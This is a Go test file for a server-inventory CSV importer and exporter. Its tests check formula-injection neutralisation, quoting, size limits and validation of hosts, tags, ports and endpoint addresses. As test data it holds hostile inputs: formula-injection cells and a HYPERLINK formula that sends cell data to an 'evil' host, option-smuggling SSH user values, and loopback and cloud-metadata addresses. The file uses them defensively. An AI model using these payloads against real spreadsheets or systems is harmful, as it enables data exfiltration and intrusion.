package importexport

import (
	"bytes"
	"encoding/csv"
	"errors"
	"reflect"
	"strings"
	"testing"
	"time"
)

// sampleDoc covers injection leads, quotes, escapes, Unicode, notes with
// tabs and line breaks, multi-tag cells, every endpoint kind, settings
// and a jump host by name.
func sampleDoc() Doc {
	return Doc{
		Meta: Meta{Workspace: "Client A", ExportedAt: time.Date(2026, 12, 5, 10, 0, 0, 0, time.UTC)},
		Folders: []Folder{
			{Path: []string{"DC1"}, Settings: Settings{Environment: "prod", SSHUser: "ops", DefaultTags: &[]string{"site:fra"}}},
			{Path: []string{"DC1", "Rack/A12"}, Settings: Settings{SSHPort: 2222, DefaultTags: &[]string{}}},
			{Path: []string{`We\ird`}},
		},
		Hosts: []Host{
			{Name: "=1+1", Folder: []string{"DC1", "Rack/A12"}, Notes: "=SUM(A1)\nsecond line",
				Tags:     []string{"role:db", "os:ubuntu 24"},
				Settings: Settings{Environment: "staging", SSHUser: "root", SSHPort: 2200, JumpHost: "bastion"},
				Endpoints: []Endpoint{
					{Kind: "ssh", Address: "10.0.0.5"},
					{Kind: "bmc", Address: "10.0.1.5", Port: 8443, Driver: "idrac"},
					{Kind: "https", Address: "panel.example.com", Port: 443},
				}},
			{Name: "'=quoted", Folder: []string{`We\ird`}, Notes: "\tstarts with a tab"},
			{Name: "-dash", Notes: "\rstarts with CR", Tags: []string{"k:=v"}},
			{Name: "@at", Notes: "+plus", Endpoints: []Endpoint{{Kind: "bmc", Address: "2001:db8::5"}}},
			{Name: "'plain quote"},
			{Name: "Sunucu-ğüş", Folder: []string{"DC1"}, Settings: Settings{SSHUser: "-n"},
				Endpoints: []Endpoint{{Kind: "ssh", Address: "bastion.example.com", Port: 22}}},
			{Name: "bastion", Endpoints: []Endpoint{{Kind: "ssh", Address: "bastion.example.com"}}},
		},
	}
}

// stripLines zeroes the parser-assigned lines for comparison.
func stripLines(d Doc) Doc {
	for i := range d.Hosts {
		d.Hosts[i].Line = 0
	}
	for i := range d.Folders {
		d.Folders[i].Line = 0
	}
	return d
}

func TestCSVRoundTrip(t *testing.T) {
	t.Parallel()
	want := sampleDoc()
	// "-n" is not a valid SSH user; use a valid one for the round trip.
	want.Hosts[5].Settings.SSHUser = "admin"
	var buf bytes.Buffer
	if err := WriteCSV(&buf, want); err != nil {
		t.Fatal(err)
	}
	got, err := ReadCSV(bytes.NewReader(buf.Bytes()), DefaultLimits)
	if err != nil {
		t.Fatal(err)
	}
	if got.ErrorCount != 0 {
		t.Fatalf("errors: %+v", got.Errors)
	}
	if !reflect.DeepEqual(stripLines(got).Hosts, want.Hosts) {
		t.Fatalf("round trip differs:\n got %+v\nwant %+v", got.Hosts, want.Hosts)
	}
	// Written again, the file is identical.
	var again bytes.Buffer
	if err := WriteCSV(&again, got); err != nil {
		t.Fatal(err)
	}
	if again.String() != buf.String() {
		t.Fatal("second export differs from the first")
	}
}

func TestCSVInjectionNeutralised(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	if err := WriteCSV(&buf, sampleDoc()); err != nil {
		t.Fatal(err)
	}
	rows, err := csv.NewReader(bytes.NewReader(buf.Bytes())).ReadAll()
	if err != nil {
		t.Fatal(err)
	}
	prefixed := 0
	for _, row := range rows {
		for _, cell := range row {
			if cell != "" && strings.IndexByte("=+-@\t\r", cell[0]) >= 0 {
				t.Errorf("cell %q starts with a formula lead", cell)
			}
			if strings.HasPrefix(cell, "'") {
				prefixed++
			}
		}
	}
	if prefixed < 8 {
		t.Errorf("only %d cells were prefixed", prefixed)
	}
	for _, s := range []string{"=", "+1", "-1", "@x", "\tx", "\rx", "'x", "''", "x", "", "'=x"} {
		if got := unneutralise(neutralise(s)); got != s {
			t.Errorf("round trip of %q gave %q", s, got)
		}
	}
	if got := unneutralise("'abc"); got != "'abc" {
		t.Errorf("a genuine leading quote was removed: %q", got)
	}
}

// TestCSVQuotedForSemicolonLocales: spreadsheets whose list separator is
// ";" split unquoted fields on it, so every field is written quoted (T35).
func TestCSVQuotedForSemicolonLocales(t *testing.T) {
	t.Parallel()
	fullWidthEq := string(rune(0xff1d))
	d := Doc{Hosts: []Host{{Name: `x;=HYPERLINK("http://evil/?"&A1,"x")`, Notes: "\n=cmd", Tags: []string{"k:" + fullWidthEq + "1"}},
		{Name: fullWidthEq + "SUM(1)"}}}
	var buf bytes.Buffer
	if err := WriteCSV(&buf, d); err != nil {
		t.Fatal(err)
	}
	for _, line := range strings.Split(strings.TrimSuffix(buf.String(), "\n"), "\n") {
		if !strings.HasPrefix(line, `"`) && !strings.HasPrefix(line, `=cmd"`) {
			t.Errorf("unquoted record start: %q", line)
		}
	}
	if !strings.Contains(buf.String(), `"x;=HYPERLINK(""http://evil/?""&A1,""x"")"`) {
		t.Errorf("semicolon cell not quoted as one field:\n%s", buf.String())
	}
	for _, want := range []string{`"'` + "\n=cmd" + `"`, `"'` + fullWidthEq + `SUM(1)"`} {
		if !strings.Contains(buf.String(), want) {
			t.Errorf("missing neutralised cell %q", want)
		}
	}
	got, err := ReadCSV(&buf, DefaultLimits)
	if err != nil || got.ErrorCount != 0 || !reflect.DeepEqual(stripLines(got).Hosts, d.Hosts) {
		t.Fatalf("round trip: %+v %v", got, err)
	}
}

func TestCSVWideRows(t *testing.T) {
	t.Parallel()
	if _, err := readCSVString(t, csvHead+strings.Repeat(",", 1<<20)+"\n"); !errors.Is(err, ErrTooLarge) {
		t.Fatalf("comma row: %v", err)
	}
	d, err := readCSVString(t, csvHead+strings.Repeat(",", maxCSVFields-1)+"\n")
	if err != nil || !hasCode(d.Errors, CodeColumnCount) {
		t.Fatalf("%d fields: %+v %v", maxCSVFields, d.Errors, err)
	}
	// Commas inside a quoted field are not fields.
	d, err = readCSVString(t, csvHead+`,h,"`+strings.Repeat(",", 100)+"\n"+strings.Repeat(",", 100)+`",,,,,,,,,`+"\n")
	if err != nil || d.ErrorCount != 0 || len(d.Hosts) != 1 {
		t.Fatalf("quoted commas: %+v %v", d.Errors, err)
	}
}

func TestFolderPathEscaping(t *testing.T) {
	t.Parallel()
	for _, p := range [][]string{nil, {"a"}, {"a", "b"}, {`a\b`, "c/d"}, {`\`, "/", `\/`}} {
		got, ok := splitPath(joinPath(p))
		if !ok || !reflect.DeepEqual(got, p) {
			t.Errorf("path %q: got %q, %v", p, got, ok)
		}
	}
	for _, bad := range []string{`a\`, `a\b`, `\x`} {
		if _, ok := splitPath(bad); ok {
			t.Errorf("%q accepted", bad)
		}
	}
}

const csvHead = "folder,host,notes,tags,environment,ssh_user,ssh_port,jump_host,kind,address,port,driver\n"

func readCSVString(t *testing.T, s string) (Doc, error) {
	t.Helper()
	return ReadCSV(strings.NewReader(s), DefaultLimits)
}

func TestCSVHostile(t *testing.T) {
	t.Parallel()
	big := csvHead + strings.Repeat("x", int(DefaultLimits.MaxBytes)+1-len(csvHead))
	var rows strings.Builder
	rows.WriteString(csvHead)
	for i := 0; i <= DefaultLimits.MaxRows; i++ {
		rows.WriteString(",h,,,,,,,,,,\n")
	}
	fileErrs := []struct {
		name, data string
		want       error
	}{
		{"size", big, ErrTooLarge},
		{"rows", rows.String(), ErrTooLarge},
		{"unterminated quote", csvHead + "\"a,h\n" + strings.Repeat("x,", 1000), ErrMalformed},
		{"bare quote", csvHead + "a,h\"x,,,,,,,,,,\n", ErrMalformed},
		{"invalid utf-8", csvHead + ",h\xff,,,,,,,,,,\n", ErrMalformed},
		{"wrong header", "name,address\n", ErrFormat},
		{"extra header column", strings.TrimSuffix(csvHead, "\n") + ",x\n", ErrFormat},
		{"empty", "", ErrFormat},
	}
	for _, c := range fileErrs {
		if _, err := readCSVString(t, c.data); !errors.Is(err, c.want) {
			t.Errorf("%s: err %v, want %v", c.name, err, c.want)
		}
	}

	issues := []struct {
		name, row, code string
	}{
		{"13 columns", ",h,,,,,,,,,,,\n", CodeColumnCount},
		{"long cell", ",h," + strings.Repeat("n", DefaultLimits.MaxCell+1) + ",,,,,,,,,\n", CodeCellTooLong},
		{"NUL in name", ",a\x00b,,,,,,,,,,\n", CodeInvalidName},
		{"bidi in name", ",a\u202eb,,,,,,,,,,\n", CodeInvalidName},
		{"empty name", ",,,,,,,,,,,\n", CodeInvalidName},
		{"bad escape", "a\\x,h,,,,,,,,,,\n", CodeInvalidFolder},
		{"empty folder name", "a//b,h,,,,,,,,,,\n", CodeInvalidFolder},
		{"bad tag", ",h,,nocolon,,,,,,,,\n", CodeInvalidTags},
		{"bad environment", ",h,,,production,,,,,,,\n", CodeInvalidEnvironment},
		{"bad ssh user", ",h,,,,'-rf,,,,,,\n", CodeInvalidSSHUser},
		{"bad ssh port", ",h,,,,,70000,,,,,\n", CodeInvalidPort},
		{"bad kind", ",h,,,,,,,telnet,10.0.0.1,,\n", CodeInvalidKind},
		{"loopback", ",h,,,,,,,ssh,127.0.0.1,,\n", CodeInvalidAddress},
		{"metadata", ",h,,,,,,,bmc,169.254.169.254,,\n", CodeInvalidAddress},
		{"url", ",h,,,,,,,https,http://x.example,,\n", CodeInvalidAddress},
		{"bad port", ",h,,,,,,,ssh,10.0.0.1,0x16,\n", CodeInvalidPort},
		{"driver on ssh", ",h,,,,,,,ssh,10.0.0.1,,idrac\n", CodeInvalidDriver},
		{"unknown driver", ",h,,,,,,,bmc,10.0.0.1,,ipmi\n", CodeInvalidDriver},
		{"incomplete endpoint", ",h,,,,,,,,10.0.0.1,,\n", CodeIncompleteEndpoint},
		{"conflicting rows", ",h,a,,,,,,,,,\n,h,b,,,,,,,,,\n", CodeHostConflict},
		{"control in notes", ",h,a\x01b,,,,,,,,,\n", CodeInvalidNotes},
		{"bad jump host", ",h,,,,,,\u200b,,,,\n", CodeInvalidJumpHost},
	}
	for _, c := range issues {
		d, err := readCSVString(t, csvHead+c.row)
		if err != nil {
			t.Errorf("%s: %v", c.name, err)
			continue
		}
		if !hasCode(d.Errors, c.code) {
			t.Errorf("%s: errors %+v, want %s", c.name, d.Errors, c.code)
		}
	}
}

func hasCode(issues []Issue, code string) bool {
	for _, i := range issues {
		if i.Code == code {
			return true
		}
	}
	return false
}

func TestCSVRowsAndLines(t *testing.T) {
	t.Parallel()
	data := "\xEF\xBB\xBF" + strings.ReplaceAll(csvHead+
		"a/b,web,\"two\nlines\",\"role:web\nos:x\",lab,,,,ssh,WEB.Example.com,2222,\n"+
		"a/b,WEB,,,,,,,bmc,10.0.0.9,,supermicro\n"+
		",lone,,,,,,,,,,\n"+
		",bad,,,,,,,ssh,127.0.0.1,,\n", "\n", "\r\n")
	d, err := readCSVString(t, data)
	if err != nil {
		t.Fatal(err)
	}
	if len(d.Hosts) != 3 {
		t.Fatalf("hosts: %+v", d.Hosts)
	}
	web := d.Hosts[0]
	want := Host{Line: 2, Name: "web", Folder: []string{"a", "b"}, Notes: "two\nlines", Tags: []string{"role:web", "os:x"},
		Settings: Settings{Environment: "lab"},
		Endpoints: []Endpoint{{Kind: "ssh", Address: "web.example.com", Port: 2222},
			{Kind: "bmc", Address: "10.0.0.9", Driver: "supermicro"}}}
	if !reflect.DeepEqual(web, want) {
		t.Fatalf("web:\n got %+v\nwant %+v", web, want)
	}
	if d.Hosts[1].Endpoints != nil {
		t.Errorf("lone host has endpoints: %+v", d.Hosts[1].Endpoints)
	}
	if len(d.Errors) != 1 || d.Errors[0].Line != 7 || d.Errors[0].Code != CodeInvalidAddress {
		t.Errorf("errors: %+v", d.Errors)
	}
}

func TestCSVDuplicateAfterCleaning(t *testing.T) {
	t.Parallel()
	// " web" and "web" are one host name after trimming: merged, not
	// duplicated, because rows group by the trimmed name.
	d, err := readCSVString(t, csvHead+",web,,,,,,,,,,\n, web ,,,,,,,,,,\n")
	if err != nil || len(d.Hosts) != 1 || d.ErrorCount != 0 {
		t.Fatalf("hosts %+v errors %+v err %v", d.Hosts, d.Errors, err)
	}
}

func TestIssueCap(t *testing.T) {
	t.Parallel()
	var b strings.Builder
	b.WriteString(csvHead)
	for i := 0; i < MaxIssues+50; i++ {
		b.WriteString(",h,,,,,,,,,,,\n") // 13 columns
	}
	d, err := readCSVString(t, b.String())
	if err != nil {
		t.Fatal(err)
	}
	if len(d.Errors) != MaxIssues || d.ErrorCount != MaxIssues+50 {
		t.Fatalf("kept %d, counted %d", len(d.Errors), d.ErrorCount)
	}
}
